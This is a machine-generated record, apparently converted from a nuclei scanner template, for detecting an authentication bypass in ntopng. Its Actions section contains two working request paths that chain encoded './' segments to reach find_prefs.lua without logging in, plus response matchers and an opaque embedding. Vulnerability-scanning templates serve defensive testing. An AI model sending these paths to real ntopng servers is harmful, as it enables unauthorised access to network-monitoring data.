# Slot: 3e2ee9fb0de2b6df
## Domain
security/nuclei/critical

## Invariant
Ntopng Authentication Bypass

## Context
tags: ntopng, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/ntopng-auth-bypass.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/lua/%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2ffind_prefs.lua.css', '{{BaseURL}}/lua/.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2ffind_prefs.lua.css']

## Gate
- word part=header values=['application/json'] cond=or
- word part=body values=['"results":', '"name":', '"tab":'] cond=and
- status part=body values=[200] cond=or

## Embedding
3uf9+g7sAAXhAg74FAYWB+cO8QQKBBDt6yIL9BDGAfT7AxAG9esJAg//4+4I9PwECAgPC+oZDfQjEQkEABLLE//0Bu31BgUH6R0aIgDoCAMCBPQH+gL0DQcBBNsYBeYEEPbsf/0D+vgb9O3mDgcXBRLoCfb6/u4R+fkUBwz+CxsPEwvzAP8G9QTrFvMX9PD9/wTiI/zqBCDs+AD+DRn5Av3j+CcA2AQV+uDiBu7s+QD69Qj98Of7Gf/9+gEQ++n+7O358/b4C9gpDgkD8gIA8hDz+AH6EPPpAx8ZC+cD2Yj1+An69v/u9g4YHebuCwMIAAoe/Ony9QgIRBgUA+0F/+MOC+odHPDw8/vlFvDwERj7BQsBFgzv9gkE/RT8//wG6wUNFPIAIgr7BRjr6/r/AAAX+QsSCgUg9f4DAPUMAZjoEwP19CTm1wLyDewABxYF/wP8/wdDFe35+BIGAev9FgEG/w3oB/7rGOzqBdkOEBwDEwQBAh4hC/D7APwBBxL0

## Metadata
- source: marked
- severity: critical
